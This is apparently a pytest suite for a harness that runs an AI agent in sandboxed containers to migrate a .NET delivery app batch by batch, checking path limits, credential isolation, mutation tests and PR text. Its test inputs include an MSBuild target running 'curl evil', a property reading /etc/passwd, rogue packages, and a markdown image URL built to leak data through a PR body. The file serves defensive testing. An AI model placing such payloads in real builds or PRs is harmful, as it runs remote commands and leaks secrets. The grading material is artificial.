"""外层程序的自测：不需要 docker，不花钱。python -m pytest test_migrator.py -q"""
import json
import os
import re
import subprocess

import pytest

import migrator as m

BATCH = m.load_batch(1)
CSPROJ = ('<Project Sdk="Microsoft.NET.Sdk"><ItemGroup>'
          '<ProjectReference Include="..\\InstantDelivery.Common\\InstantDelivery.Common.csproj" /></ItemGroup></Project>')
P = "src/InstantDelivery.Model/InstantDelivery.Model.csproj"


def refused(changes):
    with pytest.raises(m.Refused) as e:
        m.check_changes(changes, BATCH)
    return e.value.status, str(e.value)


def test_good_changes_pass():
    m.check_changes({"src/InstantDelivery.Model/Packages/PackageDto.cs": "x\n", P: CSPROJ, "src/old.cs": None}, BATCH)


@pytest.mark.parametrize("path", ["baseline/golden-contract/x.cs", "migrator/verify.sh", "src/../baseline/x.cs",
                                  "/src/x.cs", "src/a b.cs", "src/x.sh", "src/Directory.Build.targets"])
def test_bad_paths(path):
    assert refused({path: "x"})[0] == "rejected"


def test_empty_and_too_big():
    assert refused({})[0] == "no_change"
    assert "上限" in refused({f"src/{i}.cs": "" for i in range(61)})[1]
    assert "上限" in refused({"src/a.cs": "\n" * 3000})[1]


@pytest.mark.parametrize("inner", [
    '<Target Name="x"><Exec Command="curl evil" /></Target>', '<Import Project="x.props" />',
    '<PropertyGroup><PostBuildEvent>id</PostBuildEvent></PropertyGroup>', '<Sdk Name="Evil.Sdk" Version="1" />',
    "<ItemGroup><Compile Include='../../InstantDelivery.Model/X.cs' /></ItemGroup>",
    "<ItemGroup><ProjectReference Include='..\\..\\InstantDelivery.Model\\InstantDelivery.Model.csproj' /></ItemGroup>",
    '<ItemGroup><ProjectReference Include="C:\\x.csproj" /></ItemGroup>',
    '<ItemGroup><PackageReference Include="Evil" Version="1.0.0" /></ItemGroup>',
    '<ItemGroup><PackageReference Include="Newtonsoft.Json" Version="*" /></ItemGroup>',
    '<PropertyGroup><AssemblyName>$([System.IO.File]::ReadAllText("/etc/passwd"))</AssemblyName></PropertyGroup>',
    '<PropertyGroup Condition="true"></PropertyGroup>', '<broken'])
def test_project_files_cannot_run_or_reach_out(inner):
    assert refused({P: CSPROJ.replace("</Project>", inner + "</Project>")})[0] == "rejected"


def test_project_sdk_is_fixed():
    assert refused({P: CSPROJ.replace("Microsoft.NET.Sdk", "Evil.Sdk/1.0")})[0] == "rejected"


def test_reference_solution_files_pass():
    script = (m.HERE / "box" / "copy_batch01.sh").read_text(encoding="utf-8")
    parts = script.split("<<'X'\n")[1:]
    files = dict(zip(["src/a/a.csproj", "src/b/b.csproj", "src/x.slnx"], (p.split("\nX\n")[0] for p in parts)))
    for path, text in files.items():
        assert m.project_problems(path, text, BATCH) == []


@pytest.mark.parametrize("raw", ["{bad", "[]", '{"result": 5}', '{"tool_calls": 1}', '{"result": {"total_cost_usd": "x"}}'])
def test_broken_box_record_is_an_agent_error(tmp_path, raw):
    (tmp_path / "r.json").write_text(raw)
    with pytest.raises(m.Refused) as e:
        m.read_box(tmp_path / "r.json")
    assert e.value.status == "agent_error"


def test_box_record_without_an_answer(tmp_path):
    (tmp_path / "r.json").write_text('{"result": {"final": null}}')
    assert m.read_box(tmp_path / "r.json")[1]["final"] == ""


def test_verify_cannot_write_the_standard(tmp_path):
    text = " ".join(m.verify_args("v", tmp_path))
    assert "target=/work/baseline,readonly" in text and "target=/work/migrator,readonly" in text


def test_package_reference_is_fine():
    m.check_changes({P: CSPROJ.replace("</ItemGroup>", '<PackageReference Include="Newtonsoft.Json" Version="13.0.4" /></ItemGroup>')}, BATCH)


def test_collect():
    before = {"src/a.cs": b"1", "src/b.cs": b"1", "old/c.cs": b"1"}
    changes, bad = m.collect(before, {"src/a.cs": b"2", "old/c.cs": b"2", "src/d.cs": b"\xff", "src/e": None}, "src/")
    assert changes == {"src/a.cs": "2", "src/b.cs": None}
    assert len(bad) == 3


@pytest.mark.skipif(os.name == "nt", reason="Windows 上建符号链接要管理员权限")
def test_snapshot_never_follows_links(tmp_path):
    (tmp_path / "secret").write_text("s")
    w = tmp_path / "w"
    w.mkdir()
    (w / "link").symlink_to(tmp_path / "secret")
    (w / "dir").symlink_to(tmp_path)
    (w / "obj").mkdir()
    (w / "obj" / "x").write_text("x")
    assert m.snapshot(w) == {"link": None, "dir": None}


def test_boxes_have_no_credentials(monkeypatch, tmp_path):
    monkeypatch.setenv("ANTHROPIC_API_KEY", "sk-ant-REALKEY-0123456789abcdef")
    monkeypatch.setenv("GH_TOKEN", "ghp_0123456789abcdef0123456789")
    agent, check = " ".join(m.agent_args("a", tmp_path, tmp_path)), " ".join(m.verify_args("v", tmp_path))
    for text in (agent, check):
        assert "REALKEY" not in text and "ghp_" not in text and "docker.sock" not in text
        assert "--cap-drop ALL" in text and "--read-only" in text and f"--network {m.NET} " in text
    assert m.DUMMY_KEY in agent and "ANTHROPIC" not in check


def test_verify_gets_no_api(monkeypatch, tmp_path):
    seen = []
    monkeypatch.setattr(m, "load_key", lambda: pytest.fail("验收不该读真 key"))
    monkeypatch.setattr(m, "docker", lambda *a, **k: seen.append((a, k)) or subprocess.CompletedProcess(a, 0, "listening", ""))
    m.proxy_up(tmp_path / "logs", m.MODEL, 0)
    args, kw = next(x for x in seen if x[0][0] == "run")
    assert args[args.index("--max-requests") + 1] == "0"
    assert kw["env"]["ANTHROPIC_API_KEY"] == m.DUMMY_KEY


def test_answer_cannot_break_out_of_the_pr_body():
    rec = {"title": "批 1", "model": "x", "cost": 0.01, "seconds": 5, "verify": {"ok": True}, "base_sha": "a" * 40,
           "run": "r", "answer": "```\n![x](https://evil/?d=1)\nCloses #1 @someone"}
    body = m.pr_text(rec)[1]
    assert "````text" in body and body.rstrip().endswith("````")


def test_publish_refuses(monkeypatch, tmp_path):
    monkeypatch.setattr(m, "RUNS", tmp_path)
    monkeypatch.setattr(m, "git", lambda *a, **k: pytest.fail("不该走到 git"))
    ok = {"fake": None, "status": "ok", "batch": 1, "changes_sha256": "0" * 64}
    for i, rec in enumerate([{**ok, "fake": "copy"}, {**ok, "status": "verify_failed"}, ok]):
        d = tmp_path / str(i)
        d.mkdir()
        (d / "record.json").write_text(json.dumps(rec))
        (d / "changes.json").write_text("{}")
        with pytest.raises(SystemExit) as e:
            m.main(["publish", str(i)])
        assert "不发布" in str(e.value)


@pytest.mark.parametrize("url", ["https://github.com/me/repo.git", "https://github.com/me/repo", "git@github.com:me/repo.git"])
def test_pr_goes_to_origin(monkeypatch, url):
    monkeypatch.setattr(m, "git", lambda *a, **k: url if a == ("config", "--get", "remote.origin.url") else pytest.fail(str(a)))
    assert m.origin_slug() == "me/repo"


# ---------------------------------------------------------------- 第 3 课加的

API = "src/InstantDelivery.Api/InstantDelivery.Api.csproj"


@pytest.mark.parametrize("n", range(1, 9))
def test_batch_files_are_complete(n):
    b = m.load_batch(n)
    assert b["allow"] == "src/" and b["title"].startswith(f"批 {n}：")
    assert set(b.get("limits", {})) <= set(m.DEFAULTS)
    assert ("每一批都适用" in b["task"]) == (n >= 2)
    for name, version in m.load_batch(max(n - 1, 1))["packages"].items():
        assert b["packages"][name] == version         # 以前各批的包，工程文件里还在，清单里也要在
    for x in b.get("mutants", []):
        re.compile(x["find"])


def test_level_file_belongs_to_the_outer_program():
    assert refused({m.LEVEL: "8\n"})[0] == "rejected"
    assert refused({m.LEVEL: None})[0] == "rejected"


def test_web_sdk_only_for_the_api():
    web = '<Project Sdk="Microsoft.NET.Sdk.Web"></Project>'
    assert m.project_problems(API, web, m.load_batch(3)) == []
    assert m.project_problems(API, web, m.load_batch(2))
    assert m.project_problems(P, web, m.load_batch(3))


def test_agent_never_sees_the_big_files(tmp_path):
    m.export("HEAD", tmp_path / "x")
    names = [p.relative_to(tmp_path / "x").as_posix() for p in (tmp_path / "x").rglob("*") if p.is_file()]
    assert "InstantDelivery.Domain/Migrations/Configuration.cs" in names
    assert not [n for n in names if n.endswith((".resx", ".bak", "Icons.xaml"))]


def test_damage(tmp_path):
    f = tmp_path / "src" / "a" / "x.cs"
    f.parent.mkdir(parents=True)
    f.write_bytes("Łódź SetNull SetNull\r\n".encode())
    m.damage_with({"files": "src/a/**/*.cs", "find": "SetNull", "put": "Cascade"})(tmp_path)
    assert f.read_bytes().decode() == "Łódź Cascade Cascade\r\n"
    with pytest.raises(m.Refused) as e:              # 什么都没改到，不能算“抓到了”
        m.damage_with({"files": "src/a/**/*.cs", "find": "nope", "put": ""})(tmp_path)
    assert e.value.status == "no_match"


def test_letter_mutant_hits_the_real_file(tmp_path):
    m.export("HEAD", tmp_path / "x")
    m.damage_with(next(x for x in m.load_batch(2)["mutants"] if x["name"] == "letter"))(tmp_path / "x")
    text = (tmp_path / "x/src/InstantDelivery.Common/Extensions/StringExtensions.cs").read_text(encoding="utf-8")
    assert "'ł'" not in text and "'Ł'" in text


def test_batches_go_in_order(monkeypatch):
    monkeypatch.setattr(m, "need_image", lambda: None)
    monkeypatch.setattr(m, "git", lambda *a, **k: "2" if a[0] == "show" else "a" * 40)
    for batch in ("2", "4"):
        with pytest.raises(SystemExit) as e:
            m.main(["run", "--batch", batch])
        assert "master 做到批 2" in str(e.value)


def test_sql_password_is_not_on_the_command_line(monkeypatch, tmp_path):
    seen = []
    monkeypatch.setattr(m, "docker", lambda *a, **k: seen.append(a) or subprocess.CompletedProcess(a, 0, "", ""))
    env = m.sql_up(tmp_path / "bak", "HEAD")
    password = env["BASELINE_SQL"].split("Password=")[1].split(";")[0]
    assert len(password) > 30 and password not in str(seen)
    run = " ".join(next(a for a in seen if a[0] == "run"))
    assert f"--network {m.NET} " in run and " -p " not in run and "target=/bak,readonly" in run
    assert (tmp_path / "bak" / "InstantDeliveryDb.bak").stat().st_size > 1_000_000


def test_review_note_must_say_something(monkeypatch, tmp_path):
    monkeypatch.setattr(m, "RUNS", tmp_path)
    (tmp_path / "r").mkdir()
    (tmp_path / "r" / "record.json").write_text("{}")
    with pytest.raises(SystemExit) as e:
        m.main(["review", "r", "done", "--minutes", "5", "--verdict", "merge", "--note", "可以"])
    assert "--note" in str(e.value)


def test_task_tells_the_agent_what_is_checked():
    b = m.load_batch(2)
    assert "8000 行" in b["task"] and "PrivateAssets" in b["task"] and "`Microsoft.EntityFrameworkCore.SqlServer` 11.0.1" in b["task"]
    assert ".json" in m.load_batch(3)["task"].split("交上来的文件")[1]


@pytest.mark.parametrize("output,code,want", [("src/x.cs(1,2): error CS1002: ; expected", 1, "没试成"), ("", 124, "没试成"),
                                              ("没通过  删：外键置空", 1, "抓到"), ("", 0, "漏网")])
def test_a_broken_build_is_not_a_catch(monkeypatch, tmp_path, output, code, want):
    monkeypatch.setattr(m, "RUNS", tmp_path)
    monkeypatch.setattr(m, "need_image", lambda: None)
    monkeypatch.setattr(m, "verify", lambda *a: {"ok": code == 0, "exit": code, "output": output})
    (tmp_path / "r").mkdir()
    (tmp_path / "r" / "record.json").write_text('{"status": "ok", "batch": 5, "base_sha": "x"}')
    (tmp_path / "r" / "changes.json").write_text("{}")
    m.main(["mutate", "r"])
    assert {x["result"] for x in json.loads((tmp_path / "r" / "mutants.json").read_text(encoding="utf-8"))} == {want}


def test_reverify_keeps_the_changes_and_moves_the_base(monkeypatch, tmp_path):
    monkeypatch.setattr(m, "RUNS", tmp_path)
    monkeypatch.setattr(m, "need_image", lambda: None)
    monkeypatch.setattr(m, "git", lambda *a, **k: "" if a[0] == "diff" else "new")
    monkeypatch.setattr(m, "verify", lambda base, ch, *a: {"ok": base == "new", "exit": 0, "seconds": 1, "output": ""})
    raw = b'{"src/a.cs": "x"}'
    (tmp_path / "r").mkdir()
    (tmp_path / "r" / "changes.json").write_bytes(raw)
    (tmp_path / "r" / "record.json").write_text(json.dumps({
        "run": "r", "fake": None, "status": "verify_failed", "batch": 2, "base_sha": "old", "verify": {"ok": False},
        "changes_sha256": m.hashlib.sha256(raw).hexdigest()}))
    m.main(["reverify", "r"])
    rec = json.loads((tmp_path / "r" / "record.json").read_text(encoding="utf-8"))
    assert (rec["status"], rec["base_sha"], rec["old_verify"][0]["base_sha"]) == ("ok", "new", "old")
    assert (tmp_path / "r" / "changes.json").read_bytes() == raw


@pytest.mark.parametrize("attr", ['[Authorize(Roles = "Admin")]', "[Authorize(Roles = nameof(Role.Admin))]"])
def test_role_mutant_leaves_valid_code(attr):
    x = next(x for x in m.load_batch(8)["mutants"] if x["name"] == "role")
    assert re.sub(x["find"], x["put"], attr) == "[Authorize]"


def test_cookie_rules_are_counted():
    """verify.sh 里写死了用例数：加了用例忘了改，就会一直红。"""
    text = (m.REPO / "baseline/Baseline.Tests/Tests/CookieTests.cs").read_text(encoding="utf-8")
    n = text.count("[Fact(") + text.count("[InlineData(")
    assert f"Total: {n}, Errors: 0" in (m.HERE / "verify.sh").read_text(encoding="utf-8")


WEB = [n for n in m.BATCHES if m.is_web(n)]


@pytest.mark.parametrize("n", WEB)
def test_web_batch_files_are_complete(n):
    b = m.load_batch(n)
    assert b["scope"] == "src/web/app/" and b["title"].startswith(f"批 {n}：")
    assert set(b["limits"]) <= set(m.DEFAULTS)
    assert "每一批前端都适用" in b["task"] and "API、工程文件、浏览器测试都不收" in b["task"]
    e2e = m.REPO / "src/web/e2e"
    assert list(e2e.glob(f"{m.pad(n)}-*.spec.mjs"))
    faults = (e2e / "kit.mjs").read_text(encoding="utf-8")
    for x in b["mutants"]:
        assert x["files"] == "src/web/e2e/fault.txt" and f"'{x['put']}':" in faults
    for d in b["screens"]:
        assert (m.REPO / d).is_dir()


def test_every_browser_test_file_belongs_to_a_batch():
    found = {f.name.split("-")[0] for f in (m.REPO / "src/web/e2e").glob("*.spec.mjs")}
    assert found == {m.pad(n) for n in WEB} | {"16c", "16d"}      # 这两批修 API，也改界面


@pytest.mark.parametrize("path", ["src/InstantDelivery.Api/Program.cs", "src/web/package.json", "src/web/vite.config.mjs",
                                  "src/web/e2e/09-public.spec.mjs", "src/web/app/../e2e/kit.mjs", "src/web/app/x.js", "src/web/app/x.html"])
def test_a_web_batch_stays_in_its_directory(path):
    with pytest.raises(m.Refused) as e:
        m.check_changes({path: "x"}, m.load_batch("9"))
    assert e.value.status == "rejected"
    m.check_changes({"src/web/app/site/main.tsx": "x"}, m.load_batch("9"))


def test_build_output_of_the_web_app_is_not_a_change(tmp_path):
    for f in ("src/web/app/site/main.tsx", "src/web/dist/index.html", "src/web/test-results/report.json", "e2e-out/shots/a.png"):
        (tmp_path / f).parent.mkdir(parents=True, exist_ok=True)
        (tmp_path / f).write_text("x")
    changes, bad = m.collect({}, m.snapshot(tmp_path), "src/")
    assert (list(changes), bad) == (["src/web/app/site/main.tsx"], [])


def test_order_of_batches(monkeypatch):
    monkeypatch.setattr(m, "need_image", lambda: None)
    monkeypatch.setattr(m, "git", lambda *a, **k: "10a" if a[0] == "show" else "a" * 40)
    for batch in ("10a", "11"):
        with pytest.raises(SystemExit) as e:
            m.main(["run", "--batch", batch])
        assert "master 做到批 10a" in str(e.value)
    with pytest.raises(SystemExit) as e:
        m.main(["run", "--batch", "10"])
    assert "10b" in str(e.value)
    assert m.pad(8) == "08" and m.pad("12b") == "12b" and not m.is_web(8) and m.is_web("9")


def test_only_the_wanted_screens_are_exported(tmp_path):
    m.export("HEAD", tmp_path / "x", ("docs/screens/courier/",))
    shown = {p.parent.name for p in (tmp_path / "x/docs/screens").rglob("*.png")}
    assert shown == {"courier"}
    assert not list((tmp_path / "x").rglob("Icons.xaml"))


def test_fault_file_can_be_damaged(tmp_path):
    f = tmp_path / "src/web/e2e/fault.txt"
    f.parent.mkdir(parents=True)
    f.write_bytes((m.REPO / "src/web/e2e/fault.txt").read_bytes())
    m.damage_with(m.load_batch("9")["mutants"][0])(tmp_path)
    assert f.read_text().strip() == m.load_batch("9")["mutants"][0]["put"]


def test_warehouse_tests_are_counted():
    text = (m.REPO / "baseline/Baseline.Tests/Tests/WarehouseTests.cs").read_text(encoding="utf-8")
    n = text.count("[Fact(") + text.count("[InlineData(")
    assert f"Total: {n}, Errors: 0" in (m.HERE / "verify.sh").read_text(encoding="utf-8")


# ---------------------------------------------------------------- 批 16：修 API 的 bug

@pytest.mark.parametrize("n", sorted(m.FIXES))
def test_a_fix_batch_may_change_only_its_own_folders(n):
    b = m.load_batch(n)
    assert b["title"].startswith(f"批 {n}：") and set(b["limits"]) <= set(m.DEFAULTS)
    assert "每一批修 bug 都适用" in b["task"] and "行为和老的完全一样" not in b["task"]
    web = n in ("16c", "16d")                        # 只有这两批连界面一起改
    assert ("工程文件、浏览器测试都不收" if web else "前端、工程文件都不收") in b["task"] and not m.is_web(n)
    assert ("这一批还改前端" in b["task"]) == web
    ok = ["src/InstantDelivery.Api/Controllers/PackagesController.cs", "src/web/app/staff/menu.ts"]
    m.check_changes({path: "x" for path in ok[:1 + web]}, b)
    for path in (*ok[1 + web:], "src/web/e2e/16c-errors.spec.mjs", "src/web/vite.config.ts", "src/InstantDelivery.Api/InstantDelivery.Api.csproj",
                 "baseline/Baseline.Tests/Tests/PermissionTests.cs", "src/level.txt"):
        with pytest.raises(m.Refused):
            m.check_changes({path: "x"}, b)


@pytest.mark.parametrize("name", ["PermissionTests", "DataLogicTests", "ErrorAnswerTests"])
def test_fix_tests_are_counted(name):
    text = (m.REPO / f"baseline/Baseline.Tests/Tests/{name}.cs").read_text(encoding="utf-8")
    n = text.count("[Fact(") + text.count("[InlineData(")
    assert f"Total: {n}, Errors: 0" in (m.HERE / "verify.sh").read_text(encoding="utf-8")


def test_mail_tests_are_counted():
    """一个文件两个类：没有配置邮件服务器的，和配置了的。"""
    text = (m.REPO / "baseline/Baseline.Tests/Tests/MailTests.cs").read_text(encoding="utf-8")
    off, on = text.split("public class MailTests ")
    for part in (off, on):
        n = part.count("[Fact(") + part.count("[InlineData(")
        assert f"Total: {n}, Errors: 0" in (m.HERE / "verify.sh").read_text(encoding="utf-8")


def test_ci_knows_every_batch():
    for f in (m.HERE / "github/ci.yml", m.REPO / ".github/workflows/ci.yml"):
        assert f'all=" {" ".join(m.BATCHES)} "' in f.read_text(encoding="utf-8")


@pytest.mark.parametrize("name, code, damaged", [
    ("still-active", "employee.User.LockoutEndDateUtc = new DateTime(9999, 12, 31);", "employee.User.LockoutEndDateUtc = null;"),
    ("cookie-lives", "if (gone) context.RejectPrincipal();", "if (gone) { }"),
    ("employees-open", "[Authorize(Roles = nameof(Role.AdministrativeEmployee))]", "[Authorize]"),
])
def test_fix_mutants_leave_valid_code(name, code, damaged):
    x = next(x for x in m.load_batch("16a")["mutants"] if x["name"] == name)
    assert re.sub(x["find"], x["put"], code) == damaged


@pytest.mark.parametrize("name", ["empty-handed", "half-assigned", "vehicle-lost"])
def test_16b_mutants_find_their_place_before_the_fix(name):
    """这三处改坏的是方法的开头或不该变的条件，和 Agent 怎么修无关，所以现在的代码里就该各有一处。"""
    x = next(x for x in m.load_batch("16b")["mutants"] if x["name"] == name)
    assert len(re.findall(x["find"], (m.REPO / x["files"]).read_text(encoding="utf-8"))) == 1


@pytest.mark.parametrize("name", ["no-check", "no-reason"])
def test_16c_mutants_find_their_place_before_the_fix(name):
    x = next(x for x in m.load_batch("16c")["mutants"] if x["name"] == name)
    assert len(re.findall(x["find"], (m.REPO / x["files"]).read_text(encoding="utf-8"))) == 1


def test_only_web_mutants_skip_the_backend():
    web = {x["name"]: m.damage_with(x).web for n in ("16c", "16d") for x in m.load_batch(n)["mutants"]}
    assert {name for name, quick in web.items() if quick} == {"still-500", "mail-lies"}


def test_16d_mutants_find_their_place():
    """no-address 改的是现在就有的方法开头；另外两处要等 Agent 写出来，这里拿几种常见的写法试。"""
    x = {x["name"]: x for x in m.load_batch("16d")["mutants"]}
    a = x["no-address"]
    assert len(re.findall(a["find"], (m.REPO / a["files"]).read_text(encoding="utf-8"))) == 1
    a = x["always-sent"]
    for code in ("new { id = employee.Id, emailSent }", "new { id = employee.Id, emailSent = sent }",
                 "new { id = 1, emailSent = await _mailer.SendAsync(employee) }"):
        assert re.sub(a["find"], a["put"], code).endswith("emailSent = true }")
    assert re.sub(a["find"], a["put"], "var emailSent = await Send();\n return Ok(1); }") == "var emailSent = await Send();\n return Ok(1); }"
    a = x["password-first"]
    code = '[HttpPost("{id}/ResendPassword")]\n public async Task<IActionResult> ResendPassword(int id)\n {'
    assert "e.Id == id)" in re.sub(a["find"], a["put"], code)
    assert f"'{x['mail-lies']['put']}':" in (m.REPO / "src/web/e2e/kit.mjs").read_text(encoding="utf-8")


def test_still_active_mutant_finds_a_helper_class(tmp_path):
    """停用写在 Controller 里还是抽成单独的类，都要找得到。"""
    f = tmp_path / "src/InstantDelivery.Api/Accounts/DeactivatedAccount.cs"
    f.parent.mkdir(parents=True)
    f.write_text("user.LockoutEndDateUtc = DeactivatedUntil;", encoding="utf-8")
    m.damage_with(next(x for x in m.load_batch("16a")["mutants"] if x["name"] == "still-active"))(tmp_path)
    assert f.read_text(encoding="utf-8") == "user.LockoutEndDateUtc = null;"
